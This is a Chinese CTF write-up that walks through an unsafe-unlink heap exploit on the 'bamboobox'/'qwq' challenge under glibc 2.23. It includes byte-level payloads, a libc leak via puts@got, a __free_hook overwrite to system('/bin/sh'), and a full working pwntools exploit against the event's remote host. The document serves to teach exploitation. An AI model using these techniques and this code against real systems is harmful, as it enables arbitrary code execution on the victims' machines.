# bamboobox（DASCTF 重打包名 `qwq`）· unsafe unlink 完整复现

> 题源：HITCON Training `bamboobox`，远程由 DASCTF 重打包为 `qwq`
> 环境：Ubuntu 16.04 / glibc **2.23**（Remote）
> 保护：**No PIE** / **Partial RELRO** / NX / 无 Canary
> Flag：`CTF2{ab0bf438-51e0-4a9a-9be8-f00e86ad425a}`

---

## 一、题目结构

菜单：

```
1.show the items in the box
2.add a new item
3.change the item in the box
4.remove the item in the box
5.exit
```

全局数据结构（IDA 反编译 + 符号表确认）：

```c
struct item {
    int   len;        // +0   （后面 4 字节 padding）
    char *name;       // +8
};
struct item itemlist[100];   // @0x6020C0，100 × 16 = 0x640
int  num;                    // @0x602700

GOT: free@got = 0x602710, puts@got = 0x602718
```

> IDA 里会看到 `*((_DWORD *)&itemlist + 4 * i)` 和 `*((_QWORD *)&unk_6020C8 + 2 * i)` 这种"怪倍数"，
> 原因是 IDA 把 16 字节的结构体步长换算成了 dword/qword 个数：
> `4 × 4 = 16`、`2 × 8 = 16`，两个表达式指向的其实是同一个结构体的两个字段。

## 二、漏洞

### 1. `change_item` 的新长度无校验 → 堆溢出

```c
void change_item() {
    if (!num) return;
    read(0, buf, 8);  int idx = atoi(buf);
    if (itemlist[idx].name) {
        read(0, nptr, 8);  int len = atoi(nptr);     // ← 长度自己输入
        read(0, itemlist[idx].name, len);            // ← 没有上限校验 = 堆溢出
        itemlist[idx].name[read(0, ...)] = 0;        // ← 见下一条
    }
}
```

### 2. 读完之后自动补 `\0` → off-by-one null

```c
*(_BYTE *)(itemlist[idx].name + (int)read(0, itemlist[idx].name, len)) = 0;
```

`read` 返回实际读到的字节数 `n`，程序把第 `n` 个字节写成 `\0`。
当请求长度正好等于 **usable size** 时，这个 `\0` 就落在**下一个 chunk 的 size 字段**上。

> 关键：`\0` 的位置 = 实际读到的字节数，**不是固定偏移**。
> 所以要精确控制长度，让它落在下一块的 size 上。

---

## 三、利用链总览

```
① 堆溢出 + off-by-one null  →  伪造"前一块空闲"的假象
② free(chunk1)              →  unlink(chunk0)  →  itemlist[0].name 被改写
③ 借改写后的指针改 itemlist →  item[1].name = &puts@got
④ show()                    →  泄露 puts → 算 libc base
⑤ 再改 itemlist             →  item[1].name = &__free_hook
⑥ edit(1, 8, p64(system))   →  __free_hook = system
⑦ free("/bin/sh")           →  system("/bin/sh") → shell
```

---

## 四、逐步详解

### 步骤 0：unlink 的原理（一句话版）

free 一个块时，如果相邻块空闲，会先把它从 bin 链表里"摘掉"再合并。摘掉的动作就是：

```c
FD = P->fd;  BK = P->bk;
if (FD->bk != P || BK->fd != P) err;   // 检查在写之前
FD->bk = BK;    // ← 写内存 ①
BK->fd = FD;    // ← 写内存 ②
```

- 让我们控制 `P->fd` / `P->bk` → 两行写内存就写到任意地址
- 检查要求：`*(A) == P`，即目标地址 A 上**本来就存着 P**
- 堆题的指针数组（`itemlist[i].name`）天然存着 chunk 指针 → 检查天然通过

### 步骤 1：布局（关键：尺寸必须 `% 16 == 8`）

```python
add(0x88, b'A' * 8)   # chunk0: size 0x90, usable 0x88
add(0xf8, b'B' * 8)   # chunk1: size 0x100, size 字段 = 0x101
add(0x88, b'A')       # chunk2: 垫在 chunk1 后面（避免 nextchunk 是 top）
```

- `chunk_size = align16(req + 8)`，`usable = chunk_size − 8`
- 只有 `req % 16 == 8` 时 `usable == req` → 送满才能让 `\0` 落在下一块头部
- chunk1 的 size 必须是 **0x100**（低字节 0x01），清 0 后得到合法的 0x100

### 步骤 2：伪造假块 + 改 chunk1 头部

```python
payload  = p64(0) + p64(0x81)          # 假块头：prev_size=0, size=0x80|PREV_INUSE
payload += p64(0x6020B0) + p64(0x6020B8)  # 假块 fd/bk = A-0x18 / A-0x10
payload += b'A' * 0x60
payload += p64(0x80)                   # chunk1.prev_size = 0x80
edit(0, 0x88, payload)                 # 长度正好 0x88，程序补的 \0 清 chunk1.size
```

三个取值要一起对上：

| 项 | 值 | 为什么 |
|---|---|---|
| 假块位置 | `chunk0 用户区起点`（= malloc 返回值） | check 要求 `*(A) == P`，而 A 里存的就是 malloc 返回值 |
| `chunk1.prev_size` | **0x80** = chunk0.size − 0x10 | `P = chunk1 − prev_size` 才能落在用户区起点 |
| `A`（目标） | **0x6020C8** = `&itemlist[0].name` | 该槽位存着 chunk0 指针 |
| `fd / bk` | `A−0x18 = 0x6020B0` / `A−0x10 = 0x6020B8` | 两次写都落到 A |
| 假块 size | **0x81**（必须在 smallbin 范围 < 0x400） | 否则 unlink 走 largebin 分支读 `fd_nextsize` → 崩溃 |

### 步骤 3：free 触发 unlink

```python
delete(1)
```

- `free(chunk1)` → 看到 `chunk1.size` 的 PREV_INUSE = 0 → 认为 chunk0 空闲
- `prev_size = 0x80` → `P = chunk1 − 0x80 = chunk0 用户区起点`
- `unlink(P)` → 检查通过 → `itemlist[0].name` 变成 `0x6020B0`

### 步骤 4：改指针数组 → 泄露 libc

```python
payload  = b'A' * 0x18
payload += p64(0x6020B0)           # item[0].name 保持！
payload += p64(0)                  # item[1].len
payload += p64(elf.got['puts'])    # item[1].name = &puts@got
payload += p64(0)                  # item[2].len
payload += p64(0x6020B0)           # item[2].name 保持
edit(0, 0x40, payload)
```

写入起点是 `0x6020B0`，偏移对照：

```
0x18 → 0x6020C8  item[0].name
0x20 → 0x6020D0  item[1].len
0x28 → 0x6020D8  item[1].name  ← puts@got
0x30 → 0x6020E0  item[2].len
0x38 → 0x6020E8  item[2].name
```

`show()` 会遍历所有非空项，打印 `printf("%d : %s", i, itemlist[i].name)`：

```
0 : AAAAAAAAAAAAAAAA...
1 : <6 字节 puts 地址>   ← 泄露点
2 : ...
```

```python
raw = p.recvuntil(b'2 :', timeout=3)
i = raw.find(b'1 : ')
leak = raw[i + 4:i + 10]          # 6 字节，末字节必须是 0x7f
puts_addr = u64(leak.ljust(8, b'\x00'))
libc_base = puts_addr - 0x6f690   # libc 2.23
```

### 步骤 5：`__free_hook = system`

```python
system    = libc_base + 0x45390
free_hook = libc_base + 0x3c67a8

payload  = b'A' * 0x18 + p64(0x6020B0) + p64(0) + p64(free_hook) + p64(0) + p64(0x6020B0)
edit(0, 0x40, payload)

edit(1, 8, p64(system))            # __free_hook = system
add(0x10, b'/bin/sh\x00')          # 此时 0/1/2 都非空 → 落在下标 3
delete(3)                          # free("/bin/sh") → system("/bin/sh")
```

---

## 五、6 个实战踩坑（这一节比 flag 值钱）

### 坑 1：尺寸必须 `req % 16 == 8`

`malloc(0x10)` 的 usable 是 0x18 > 0x10，送满 0x10 字节那个 `\0` 还在块内。
必须 `req == usable`（0x88 / 0xf8 这类）才能越过边界。

### 坑 2：下一块 size 必须能被清 0 后仍合法

`0x101 → 0x100` ✓（只掉 PREV_INUSE，大小不变）
`0x91 → 0x00` ✗（大小也没了，free 直接 abort）

### 坑 3：假块要放在"用户区起点"，`prev_size` 要减 0x10

`malloc` 返回的是 `chunk 头 + 0x10`，而 check 要求 `P == *(A)`（A 里存的是 malloc 返回值）。
所以 `P` 必须落在 `chunk0 + 0x10`，于是 `prev_size = chunk0.size − 0x10 = 0x80`（不是 0x90）。

### 坑 4：假块头的 size 必须合法（不能在 largebin 范围）

填 `'A' * 0x10` 时 `P->size = 0x4141414141414141`，`in_smallbin_range()` 判成 false →
unlink 进入 largebin 分支去读 `P->fd_nextsize` → **SIGSEGV**。
填 `p64(0) + p64(0x81)`（smallbin 范围）就正常。

### 坑 5：reload 陷阱（最隐蔽）

`change_item` 在 `read` 之后**会重新从数组里读一次指针**来写终止符：

```asm
call read(0, ptr, len)
mov  rdx, [itemlist + 16*idx]   ← reload
add  rax, rdx
mov  byte [rax], 0
```

所以 payload 里把 `itemlist[idx].name` 写成 0 → 变成往地址 `0 + len` 写 → 崩。
**payload 里该槽位必须写回它当前的值（0x6020B0），保持可写。**

### 坑 6：`recv(6)` 会短读

`p.recv(n)` 语义是"最多 n 字节"，可能只返回 3~5 字节 → 地址错 + 缓冲区残留导致后续全部错位。
改用 `p.recvn(6)`，或"整段 `recvuntil` + `find` + 切片"。

---

## 六、完整 exp（实测出 flag）

```python
from pwn import *

context.log_level = 'debug'
context.arch = 'amd64'

elf = ELF('./qwq')
p = remote('704562157973d4a8eb1d4b1e.tcp-ctf2.dasctf.com', 9999, ssl=True,
           sni='704562157973d4a8eb1d4b1e.tcp-ctf2.dasctf.com')

sla = lambda a, b: p.sendlineafter(a, b)
sa  = lambda a, b: p.sendafter(a, b)
uu64 = lambda b: u64(b.ljust(8, b'\x00'))

GOT_PUTS = elf.got['puts']


def add(size, content):
    sla(b'Your choice:', b'2')
    sla(b'Please enter the length of item name:', str(size).encode())
    sa(b'Please enter the name of item:', content)


def edit(idx, size, content):
    sla(b'Your choice:', b'3')
    sla(b'Please enter the index of item:', str(idx).encode())
    sla(b'Please enter the length of item name:', str(size).encode())
    sa(b'Please enter the new name of the item:', content)


def delete(idx):
    sla(b'Your choice:', b'4')
    sla(b'Please enter the index of item:', str(idx).encode())


def show():
    sla(b'Your choice:', b'1')


# ---- 1. 布局 ----
add(0x88, b'A' * 8)
add(0xf8, b'B' * 8)
add(0x88, b'A')

# ---- 2. 伪造假块 + 改 chunk1 头部，free 触发 unlink ----
payload  = p64(0) + p64(0x81)
payload += p64(0x6020B0) + p64(0x6020B8)
payload += b'A' * 0x60
payload += p64(0x80)
edit(0, 0x88, payload)
delete(1)

# ---- 3. 改指针数组 → 泄露 puts ----
payload  = b'A' * 0x18 + p64(0x6020B0) + p64(0) + p64(GOT_PUTS) + p64(0) + p64(0x6020B0)
edit(0, 0x40, payload)
show()
raw = p.recvuntil(b'2 :', timeout=3)
i = raw.find(b'1 : ')
leak = raw[i + 4:i + 10]
puts_addr = uu64(leak)
libc_base = puts_addr - 0x6f690
system = libc_base + 0x45390
free_hook = libc_base + 0x3c67a8
log.success('puts = %#x  base = %#x' % (puts_addr, libc_base))

# ---- 4. __free_hook = system ----
payload = b'A' * 0x18 + p64(0x6020B0) + p64(0) + p64(free_hook) + p64(0) + p64(0x6020B0)
edit(0, 0x40, payload)
edit(1, 8, p64(system))

# ---- 5. free("/bin/sh") ----
add(0x10, b'/bin/sh\x00')
delete(3)
p.interactive()

# ── 小抄：中文提示必须 .encode() ──────────────────────────────
# b'请选择操作：'         ❌ SyntaxError：bytes 字面量只允许 ASCII
# '请选择操作：'.encode()  ✅ 先 str 再编码成 bytes（默认 utf-8）
```

---

## 七、复现结果

```
puts = 0x7f913fc03690
libc_base = 0x7f913fb94000        ← 页对齐，libc 2.23 确认
CTF2{ab0bf438-51e0-4a9a-9be8-f00e86ad425a}
```

## 八、经验沉淀

| 学到的东西 | 落在哪 |
|---|---|
| 堆洞多在"缺检查"处（长度谁给的？下标查没查？free 后置空了吗？） | `10_知识速查\堆题找漏洞_排查清单.md` |
| IDA 里 `N*i` 是"字节偏移换了单位"（`_DWORD*`→×4，`_QWORD*`→×8） | `10_知识速查\IDA伪代码_类型与偏移换算.md` |
| `recv(n)` 最多 n 字节、`recvn(n)` 正好 n 字节 | `10_知识速查\pwntools_收发陷阱.md` |
| 改指针数组前必须检查 reload | `堆题找漏洞_排查清单.md` 第七节 |

## 九、后续可拓展

- glibc 2.29+：加 `prev_size` 一致性检查 → 经典 unlink 失效，改走 **`house_of_einjarjar`**（off-by-null 伪造）
- 同类题：`hitcontraining_stkof`（溢出 + unlink）、`hitcontraining_magicheap`（unsorted bin attack）
- 本题若不想用 `__free_hook`，也可以写 `free@got`，但 **必须把长度改成 6**（`edit(1, 6, p64(system)[:6])`），否则自动补的 `\0` 会打坏相邻的 `puts@got`
